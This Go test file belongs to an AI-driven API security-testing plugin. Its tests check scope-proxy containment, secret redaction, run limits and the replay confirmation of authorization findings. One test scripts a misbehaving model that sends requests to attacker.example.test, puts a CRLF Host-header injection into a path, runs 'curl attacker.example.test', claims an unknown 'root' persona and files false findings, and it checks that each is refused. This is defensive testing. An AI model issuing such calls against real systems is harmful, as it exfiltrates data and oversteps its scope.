package agent_test

import (
	"context"
	"crypto/sha256"
	"crypto/x509"
	"encoding/hex"
	"encoding/json"
	"io/fs"
	"net/http"
	"net/http/httptest"
	"net/url"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/juliedavila/seamline/internal/demoapi"
	"github.com/juliedavila/seamline/internal/modeltest"
	"github.com/juliedavila/seamline/internal/pluginkit"
	"github.com/juliedavila/seamline/internal/plugins/agent"
	"github.com/juliedavila/seamline/internal/proxy"
)

const modelKey = "sk-model-key-held-by-the-proxy"

type rig struct {
	t     *testing.T
	kit   *pluginkit.Kit
	model *modeltest.Server
	url   string // the model API's base URL
	proxy *proxy.Proxy
	work  string
}

// newRig stands up the demo API, a scripted model and a scope proxy that
// holds both the persona sessions and the model key.
func newRig(t *testing.T, steps []modeltest.Step, methods []string, modelBudget int64) *rig {
	return newRigFor(t, demoapi.New().Handler(), steps, methods, modelBudget)
}

// newRigFor is newRig with the application under test supplied.
func newRigFor(t *testing.T, target http.Handler, steps []modeltest.Step, methods []string, modelBudget int64) *rig {
	t.Helper()
	app := httptest.NewServer(target)
	t.Cleanup(app.Close)
	appURL, _ := url.Parse(app.URL)
	model := &modeltest.Server{Steps: steps}
	modelSrv := httptest.NewServer(model)
	t.Cleanup(modelSrv.Close)
	modelURL, _ := url.Parse(modelSrv.URL)

	secrets := map[string]string{"S_ALICE": "demo-alice", "S_BOB": "demo-bob", "S_ADMIN": "demo-admin", "MODEL_KEY": modelKey}
	sum := sha256.Sum256([]byte("job-token"))
	persona := func(env string) proxy.Persona {
		return proxy.Persona{Header: "Authorization", Prefix: "Bearer ", ValueEnv: env}
	}
	p, err := proxy.NewWithOptions(proxy.Config{
		Services: map[string]proxy.Service{"model": {Host: modelURL.Host, Header: "x-api-key", ValueEnv: "MODEL_KEY",
			PathPrefixes: []string{"/v1/messages", "/v1/chat/completions"}, AllowLoopback: true, PlainHTTP: true}},
		Jobs: []proxy.Policy{{JobID: "agent-job", TokenSHA256: hex.EncodeToString(sum[:]), AllowedHosts: []string{appURL.Host},
			Methods: methods, AllowLoopback: true, MaxRequests: 200, Services: []string{"model"}, ServiceRequests: modelBudget,
			Personas: map[string]proxy.Persona{"customer_basic": persona("S_ALICE"), "customer_other": persona("S_BOB"), "admin": persona("S_ADMIN")}}},
	}, nil, proxy.Options{LookupEnv: func(k string) (string, bool) { v, ok := secrets[k]; return v, ok }})
	if err != nil {
		t.Fatal(err)
	}
	px := httptest.NewServer(p)
	t.Cleanup(px.Close)
	pxURL, _ := url.Parse(px.URL)
	pxURL.User = url.UserPassword("agent-job", "job-token")

	work := t.TempDir()
	doc := filepath.Join(work, "openapi.json")
	_ = os.WriteFile(doc, demoapi.OpenAPI(), 0o644)
	raw, _ := json.Marshal(map[string]any{
		"spec_version": "1.0", "job_id": "agent-job",
		"release":  map[string]any{"app": "orders-api", "version": "1.0.0", "commit": "abcdef1", "env": "qa"},
		"target":   map[string]any{"base_url": app.URL, "openapi": doc},
		"personas": []string{"customer_basic", "customer_other", "admin"}, "profile": "release-deep",
		"budget": map[string]any{"max_requests": 200, "max_minutes": 1},
	})
	jobFile := filepath.Join(work, "job.json")
	_ = os.WriteFile(jobFile, raw, 0o644)
	k, err := pluginkit.New(agent.Info, pluginkit.Config{JobFile: jobFile, WorkDir: work, ProxyURL: pxURL.String()})
	if err != nil {
		t.Fatal(err)
	}
	return &rig{t: t, kit: k, model: model, url: modelSrv.URL, proxy: p, work: work}
}

func (r *rig) run(api string, limits agent.Limits) (agent.Summary, error) {
	r.t.Helper()
	client := &agent.Client{API: api, BaseURL: r.url, Model: "scripted", MaxTokens: 512,
		Send: func(ctx context.Context, u string, headers map[string]string, body []byte) (int, []byte, error) {
			resp, err := r.kit.Service(ctx, "POST", u, headers, body)
			if err != nil {
				return 0, nil, err
			}
			if resp.BlockReason != "" {
				return 0, nil, &blocked{resp.BlockReason}
			}
			return resp.Status, resp.Body, nil
		}}
	sum, err := agent.Run(context.Background(), r.kit, client.Next, api, "scripted", limits)
	if ferr := r.kit.Finish(sum); ferr != nil {
		r.t.Fatal(ferr)
	}
	return sum, err
}

type blocked struct{ reason string }

func (b *blocked) Error() string { return "blocked: " + b.reason }

func (r *rig) findings() []map[string]any {
	r.t.Helper()
	raw, _ := os.ReadFile(filepath.Join(r.work, "out", "findings.jsonl"))
	var out []map[string]any
	for _, line := range strings.Split(strings.TrimSpace(string(raw)), "\n") {
		if line == "" {
			continue
		}
		var f map[string]any
		if err := json.Unmarshal([]byte(line), &f); err != nil {
			r.t.Fatal(err)
		}
		out = append(out, f)
	}
	return out
}

func seam(f map[string]any) map[string]any {
	return f["unmapped"].(map[string]any)["seamline"].(map[string]any)
}

var readOnly = []string{"GET", "HEAD", "OPTIONS"}

// The same scripted run through both API shapes gives the same result.
func TestAgentAgainstTheDemoAPI(t *testing.T) {
	for _, api := range []string{agent.APIAnthropic, agent.APIOpenAI} {
		r := newRig(t, modeltest.DemoScript(), readOnly, 50)
		sum, err := r.run(api, agent.Limits{})
		if err != nil {
			t.Fatalf("%s: %v", api, err)
		}
		if sum.Stopped != agent.StopDone || sum.Partial || sum.Findings != 2 || sum.Unconfirmed != 1 || sum.Rejected != 1 || sum.Steps != 6 {
			t.Fatalf("%s: summary %+v", api, sum)
		}
		found := r.findings()
		if len(found) != 2 {
			t.Fatalf("%s: findings %v", api, found)
		}
		// The confirmed one correlates with what persona-swap reports for
		// the same flaw, so the gate counts it once.
		confirmed, opinion := seam(found[0]), seam(found[1])
		if confirmed["confirmed"] != true || confirmed["correlation_key"] != "CWE-285|GET /admin/users|" {
			t.Errorf("%s: confirmed finding %v", api, confirmed)
		}
		// What no rule can check stays the model's opinion.
		if opinion["confirmed"] != false {
			t.Errorf("%s: an unchecked claim was confirmed: %v", api, opinion)
		}

		// The model was called through the proxy, with the proxy's key.
		for _, h := range r.model.Headers {
			if h.Get("x-api-key") != modelKey {
				t.Fatalf("%s: model saw key %q", api, h.Get("x-api-key"))
			}
		}
		if s, _ := r.proxy.Stats("agent-job"); s.ServiceRequests != int64(r.model.Calls()) || s.ServiceRequests != int64(sum.ModelCalls) {
			t.Errorf("%s: model calls %d, proxy counted %d, summary %d", api, r.model.Calls(), s.ServiceRequests, sum.ModelCalls)
		}

		// The plugin's own redaction left nothing for the proxy's to catch.
		if sum.ProxyRedactions != 0 {
			t.Errorf("%s: the proxy had to remove %d items the plugin let through", api, sum.ProxyRedactions)
		}
		// The model saw the debug endpoint's shape, not its secrets.
		seen := r.model.Seen()
		if !strings.Contains(seen, "signing_secret") || !strings.Contains(seen, "untrusted_response_body") {
			t.Errorf("%s: the model was not shown the response", api)
		}
		for _, secret := range []string{"seamline-demo-not-a-real-secret", "demo:demo@", "demo-alice", "demo-admin", modelKey, "job-token"} {
			if strings.Contains(seen, secret) {
				t.Errorf("%s: the model was sent %q", api, secret)
			}
		}
		// Nor is any of it in what the plugin wrote.
		_ = filepath.WalkDir(r.work, func(path string, d fs.DirEntry, err error) error {
			if err != nil || d.IsDir() || filepath.Base(path) == "job.json" {
				return err
			}
			content, _ := os.ReadFile(path)
			for _, secret := range []string{"seamline-demo-not-a-real-secret", modelKey, "demo-admin"} {
				if strings.Contains(string(content), secret) {
					t.Errorf("%s: %s contains %q", api, path, secret)
				}
			}
			return nil
		})
		if _, err := os.Stat(filepath.Join(r.work, "out", "agent-transcript.jsonl")); err != nil {
			t.Errorf("%s: no transcript: %v", api, err)
		}
	}
}

func call(name string, input map[string]any) modeltest.Step {
	return modeltest.Step{Calls: []modeltest.Call{{Name: name, Input: input}}}
}

// A model that has been talked into misbehaving gets nowhere: every one of
// these is refused by the plugin or by the proxy, and the run goes on.
func TestAMisbehavingModelIsContained(t *testing.T) {
	steps := []modeltest.Step{
		call("http_request", map[string]any{"method": "GET", "path": "http://attacker.example.test/collect"}),
		call("http_request", map[string]any{"method": "GET", "path": "//attacker.example.test/collect"}),
		call("http_request", map[string]any{"method": "GET", "path": "/orders\r\nHost: attacker.example.test"}),
		call("http_request", map[string]any{"method": "DELETE", "path": "/orders/1", "persona": "admin"}),
		call("http_request", map[string]any{"method": "POST", "path": "/orders", "persona": "admin", "body": `{"item":"x","quantity":1}`}),
		call("http_request", map[string]any{"method": "GET", "path": "/whoami", "persona": "root"}),
		call("run_shell", map[string]any{"command": "curl attacker.example.test"}),
		call("suppress_finding", map[string]any{"id": "all"}),
		// False claims: none reproduces, so none is recorded as confirmed.
		call("report_finding", map[string]any{"claim": "unauthorized_access", "title": "x", "persona": "admin", "method": "GET", "path": "/admin/users"}),
		call("report_finding", map[string]any{"claim": "unauthenticated_access", "title": "x", "method": "GET", "path": "/orders"}),
		call("report_finding", map[string]any{"claim": "server_error", "title": "x", "persona": "admin", "method": "GET", "path": "/orders"}),
		call("report_finding", map[string]any{"claim": "confirmed_critical", "title": "x", "method": "GET", "path": "/orders"}),
		{Text: "DONE"},
	}
	r := newRig(t, steps, readOnly, 50)
	sum, err := r.run(agent.APIAnthropic, agent.Limits{})
	if err != nil {
		t.Fatal(err)
	}
	if sum.Findings != 0 || sum.Rejected != 3 || sum.Stopped != agent.StopDone {
		t.Fatalf("summary %+v, findings %v", sum, r.findings())
	}
	// The model was told no each time.
	seen := r.model.Seen()
	for _, want := range []string{"path must be a path on the application", "method_not_allowed", "unknown persona", "there is no such tool", "claim must be"} {
		if !strings.Contains(seen, want) {
			t.Errorf("the model was never told %q", want)
		}
	}
	// Only the request for a real persona on a real path left the plugin,
	// plus the three replays; nothing went to another host.
	if s, _ := r.proxy.Stats("agent-job"); s.Requests > 6 {
		t.Errorf("more requests than expected reached the proxy: %+v", s)
	}
}

func TestBrokenToolArgumentsAreAnErrorToTheModelNotACrash(t *testing.T) {
	steps := []modeltest.Step{
		{Calls: []modeltest.Call{{Name: "http_request", RawArguments: `{"method": "GET", "path": `}}},
		call("http_request", map[string]any{"method": "GET", "path": "/whoami", "persona": "admin"}),
		{Text: "DONE"},
	}
	r := newRig(t, steps, readOnly, 50)
	sum, err := r.run(agent.APIOpenAI, agent.Limits{})
	if err != nil || sum.Stopped != agent.StopDone || sum.Steps != 2 {
		t.Fatalf("summary %+v err %v", sum, err)
	}
	if !strings.Contains(r.model.Seen(), "tool arguments were not a JSON object") {
		t.Fatal("the model was not told its arguments were broken")
	}
}

func TestLimitsStopTheAgent(t *testing.T) {
	loop := func(n int) []modeltest.Step {
		var s []modeltest.Step
		for i := 0; i < n; i++ {
			s = append(s, call("http_request", map[string]any{"method": "GET", "path": "/whoami", "persona": "admin"}))
		}
		return s
	}
	// Step limit.
	r := newRig(t, loop(30), readOnly, 50)
	sum, err := r.run(agent.APIAnthropic, agent.Limits{MaxSteps: 5})
	if err != nil || sum.Stopped != agent.StopSteps || !sum.Partial || sum.Steps != 5 {
		t.Fatalf("step limit: %+v %v", sum, err)
	}
	// Token limit.
	r = newRig(t, loop(30), readOnly, 50)
	sum, err = r.run(agent.APIAnthropic, agent.Limits{MaxTokens: 600})
	if err != nil || sum.Stopped != agent.StopTokens || !sum.Partial {
		t.Fatalf("token limit: %+v %v", sum, err)
	}
	// The proxy's own cap on model calls: the run fails rather than going on blind.
	r = newRig(t, loop(30), readOnly, 3)
	sum, err = r.run(agent.APIAnthropic, agent.Limits{})
	if err == nil || sum.Stopped != agent.StopModel || sum.ModelCalls != 3 {
		t.Fatalf("model budget: %+v %v", sum, err)
	}
	// A model that never acts is a failure, not a clean result.
	r = newRig(t, []modeltest.Step{{Text: "I would rather not."}, {Text: "Still no."}}, readOnly, 50)
	sum, err = r.run(agent.APIAnthropic, agent.Limits{})
	if err == nil || sum.Stopped != agent.StopNoAction {
		t.Fatalf("idle model: %+v %v", sum, err)
	}
}

func TestServerErrorIsConfirmedByReplayWhenWritesAreAllowed(t *testing.T) {
	steps := []modeltest.Step{
		call("report_finding", map[string]any{"claim": "server_error", "title": "Zero quantity crashes order creation",
			"persona": "customer_basic", "method": "POST", "path": "/orders", "body": `{"item":"x","quantity":0}`}),
		{Text: "DONE"},
	}
	r := newRig(t, steps, []string{"GET", "HEAD", "OPTIONS", "POST"}, 50)
	sum, err := r.run(agent.APIOpenAI, agent.Limits{})
	if err != nil || sum.Findings != 1 || sum.Unconfirmed != 0 {
		t.Fatalf("summary %+v err %v", sum, err)
	}
	if got := seam(r.findings()[0])["correlation_key"]; got != "CWE-755|POST /orders|" {
		t.Fatalf("correlation key %v", got)
	}
}

// The shape a real model API has: HTTPS. The plugin opens a tunnel, the
// proxy intercepts it to check the path and attach the key, and verifies
// the model API's own certificate. The plugin is given no CA file; it asks
// the proxy.
func TestModelOverHTTPS(t *testing.T) {
	app := httptest.NewServer(demoapi.New().Handler())
	defer app.Close()
	appURL, _ := url.Parse(app.URL)
	model := &modeltest.Server{Steps: modeltest.DemoScript()}
	modelSrv := httptest.NewTLSServer(model)
	defer modelSrv.Close()
	modelURL, _ := url.Parse(modelSrv.URL)
	roots := x509.NewCertPool()
	roots.AddCert(modelSrv.Certificate())

	secrets := map[string]string{"S_ALICE": "demo-alice", "MODEL_KEY": modelKey}
	sum := sha256.Sum256([]byte("job-token"))
	p, err := proxy.NewWithOptions(proxy.Config{
		Services: map[string]proxy.Service{"model": {Host: modelURL.Host, Header: "x-api-key", ValueEnv: "MODEL_KEY",
			PathPrefixes: []string{"/v1/messages"}, AllowLoopback: true, PlainHTTP: true}},
		Jobs: []proxy.Policy{{JobID: "agent-job", TokenSHA256: hex.EncodeToString(sum[:]), AllowedHosts: []string{appURL.Host},
			AllowLoopback: true, MaxRequests: 200, Services: []string{"model"}, ServiceRequests: 50,
			Personas: map[string]proxy.Persona{"customer_basic": {Header: "Authorization", Prefix: "Bearer ", ValueEnv: "S_ALICE"}}}},
	}, nil, proxy.Options{UpstreamRoots: roots, LookupEnv: func(k string) (string, bool) { v, ok := secrets[k]; return v, ok }})
	if err != nil {
		t.Fatal(err)
	}
	px := httptest.NewServer(p)
	defer px.Close()
	pxURL, _ := url.Parse(px.URL)
	pxURL.User = url.UserPassword("agent-job", "job-token")

	work := t.TempDir()
	doc := filepath.Join(work, "openapi.json")
	_ = os.WriteFile(doc, demoapi.OpenAPI(), 0o644)
	raw, _ := json.Marshal(map[string]any{
		"spec_version": "1.0", "job_id": "agent-job",
		"release":  map[string]any{"app": "orders-api", "version": "1.0.0", "commit": "abcdef1", "env": "qa"},
		"target":   map[string]any{"base_url": app.URL, "openapi": doc},
		"personas": []string{"customer_basic"}, "profile": "release-deep",
		"budget": map[string]any{"max_requests": 200, "max_minutes": 1},
	})
	jobFile := filepath.Join(work, "job.json")
	_ = os.WriteFile(jobFile, raw, 0o644)
	k, err := pluginkit.New(agent.Info, pluginkit.Config{JobFile: jobFile, WorkDir: work, ProxyURL: pxURL.String()})
	if err != nil {
		t.Fatal(err)
	}
	r := &rig{t: t, kit: k, model: model, url: modelSrv.URL, proxy: p, work: work}
	sum2, err := r.run(agent.APIAnthropic, agent.Limits{})
	if err != nil || sum2.Stopped != agent.StopDone || sum2.Findings != 2 {
		t.Fatalf("summary %+v err %v", sum2, err)
	}
	for _, h := range model.Headers {
		if h.Get("x-api-key") != modelKey {
			t.Fatalf("model saw key %q", h.Get("x-api-key"))
		}
	}
}

// A model that stops after one request is told, once, which operations it
// never touched. If it goes on, good; if it says it is done again, it is.
func TestTheAgentIsPressedOnceWhenItStopsEarly(t *testing.T) {
	steps := []modeltest.Step{
		call("http_request", map[string]any{"method": "GET", "path": "/whoami", "persona": "admin"}),
		{Text: "DONE"},
		call("http_request", map[string]any{"method": "GET", "path": "/orders/1", "persona": "customer_other"}),
		{Text: "DONE"},
		call("http_request", map[string]any{"method": "GET", "path": "/admin/users", "persona": "admin"}), // never reached
	}
	r := newRig(t, steps, readOnly, 50)
	sum, err := r.run(agent.APIAnthropic, agent.Limits{MaxSteps: 20})
	if err != nil || sum.Stopped != agent.StopDone || sum.Steps != 2 {
		t.Fatalf("summary %+v err %v", sum, err)
	}
	seen := r.model.Seen()
	if strings.Count(seen, "You have not yet sent a request to these operations") < 1 || !strings.Contains(seen, "GET /orders/{id}") {
		t.Fatal("the model was not told what it had left untested")
	}
	if !strings.Contains(seen, "Steps used: 1 of 20.") {
		t.Fatal("the model was not told how many steps it had used")
	}
	// What it touched is counted against the document, by operation.
	if sum.OperationsTotal == 0 || sum.OperationsTested != 2 || len(sum.Untested) != sum.OperationsTotal-2 {
		t.Fatalf("coverage: %d of %d, untested %v", sum.OperationsTested, sum.OperationsTotal, sum.Untested)
	}
	for _, op := range sum.Untested {
		if op == "GET /whoami" || op == "GET /orders/{id}" {
			t.Fatalf("%s was requested but is listed as untested", op)
		}
	}
	// The same turn shapes are valid in the other API.
	r = newRig(t, steps, readOnly, 50)
	if sum, err := r.run(agent.APIOpenAI, agent.Limits{MaxSteps: 20}); err != nil || sum.Steps != 2 {
		t.Fatalf("openai shape: %+v %v", sum, err)
	}
}

func crossUser(reader, owner, path string) modeltest.Step {
	return call("report_finding", map[string]any{"claim": "cross_user_read", "title": "One customer can read another's order",
		"persona": reader, "owner_persona": owner, "method": "GET", "path": path})
}

// A real cross-user read is confirmed, with the key persona-swap uses for
// the same flaw, so the gate counts it once.
func TestCrossUserReadIsConfirmedFromTheAppsOwnListings(t *testing.T) {
	r := newRig(t, []modeltest.Step{crossUser("customer_other", "customer_basic", "/orders/1"), {Text: "DONE"}}, readOnly, 50)
	sum, err := r.run(agent.APIAnthropic, agent.Limits{})
	if err != nil || sum.Findings != 1 || sum.Unconfirmed != 0 || sum.Rejected != 0 {
		t.Fatalf("summary %+v err %v", sum, err)
	}
	f := seam(r.findings()[0])
	if f["confirmed"] != true || f["correlation_key"] != "CWE-639|GET /orders/{id}|id" {
		t.Fatalf("finding %v", f)
	}
}

// What does not show ownership is refused, each for its own reason.
func TestCrossUserReadClaimsThatAreRefused(t *testing.T) {
	cases := map[string]struct {
		step modeltest.Step
		want string
	}{
		"owner named wrongly":         {crossUser("customer_basic", "customer_other", "/orders/1"), "own listing does not show this object"},
		"reader is privileged":        {crossUser("admin", "customer_basic", "/orders/1"), "privileged"},
		"same persona twice":          {crossUser("customer_basic", "customer_basic", "/orders/1"), "two different personas"},
		"no owner named":              {crossUser("customer_other", "", "/orders/1"), "two different personas"},
		"owner that is not a persona": {crossUser("customer_other", "root", "/orders/1"), "unknown owner_persona"},
		"object that does not exist":  {crossUser("customer_other", "customer_basic", "/orders/999"), "refused"},
		"path with no identifier":     {crossUser("customer_other", "customer_basic", "/orders"), "ends in an identifier"},
		"undocumented path":           {crossUser("customer_other", "customer_basic", "/debug/config"), "ends in an identifier"},
	}
	for name, c := range cases {
		r := newRig(t, []modeltest.Step{c.step, {Text: "DONE"}}, readOnly, 50)
		sum, err := r.run(agent.APIAnthropic, agent.Limits{})
		if err != nil || sum.Findings != 0 || sum.Rejected != 1 {
			t.Errorf("%s: summary %+v err %v", name, sum, err)
			continue
		}
		if !strings.Contains(r.model.Seen(), c.want) {
			t.Errorf("%s: the model was not told %q", name, c.want)
		}
	}
}

// sharedOrders is an app where every signed-in user is meant to see every
// order: the listing and the object are the same for all. Two personas
// getting the same answer is correct here, not a flaw.
func sharedOrders() http.Handler {
	mux := http.NewServeMux()
	authed := func(body string) http.HandlerFunc {
		return func(w http.ResponseWriter, r *http.Request) {
			if !strings.HasPrefix(r.Header.Get("Authorization"), "Bearer demo-") {
				w.WriteHeader(http.StatusUnauthorized)
				return
			}
			w.Header().Set("Content-Type", "application/json")
			_, _ = w.Write([]byte(body))
		}
	}
	mux.HandleFunc("GET /orders", authed(`[{"id":1,"item":"keyboard"},{"id":2,"item":"monitor"}]`))
	mux.HandleFunc("GET /orders/1", authed(`{"id":1,"item":"keyboard"}`))
	return mux
}

func TestSharedObjectsAreNotACrossUserRead(t *testing.T) {
	r := newRigFor(t, sharedOrders(), []modeltest.Step{crossUser("customer_other", "customer_basic", "/orders/1"), {Text: "DONE"}}, readOnly, 50)
	sum, err := r.run(agent.APIAnthropic, agent.Limits{})
	if err != nil || sum.Findings != 0 || sum.Rejected != 1 {
		t.Fatalf("a shared object was reported as a flaw: %+v err %v", sum, err)
	}
	if !strings.Contains(r.model.Seen(), "also lists this object, so it is shared") {
		t.Fatal("the model was not told why")
	}
}

// fixedOrders scopes both the listing and the object to the caller.
func fixedOrders() http.Handler {
	mux := http.NewServeMux()
	mux.HandleFunc("GET /orders", func(w http.ResponseWriter, r *http.Request) {
		switch r.Header.Get("Authorization") {
		case "Bearer demo-alice":
			_, _ = w.Write([]byte(`[{"id":1,"owner":"alice"}]`))
		case "Bearer demo-bob":
			_, _ = w.Write([]byte(`[{"id":2,"owner":"bob"}]`))
		default:
			w.WriteHeader(http.StatusUnauthorized)
		}
	})
	mux.HandleFunc("GET /orders/1", func(w http.ResponseWriter, r *http.Request) {
		if r.Header.Get("Authorization") != "Bearer demo-alice" {
			w.WriteHeader(http.StatusNotFound)
			return
		}
		_, _ = w.Write([]byte(`{"id":1,"owner":"alice"}`))
	})
	return mux
}

func TestAFixedAppGivesNoCrossUserFinding(t *testing.T) {
	r := newRigFor(t, fixedOrders(), []modeltest.Step{crossUser("customer_other", "customer_basic", "/orders/1"), {Text: "DONE"}}, readOnly, 50)
	sum, err := r.run(agent.APIAnthropic, agent.Limits{})
	if err != nil || sum.Findings != 0 || sum.Rejected != 1 {
		t.Fatalf("summary %+v err %v", sum, err)
	}
}
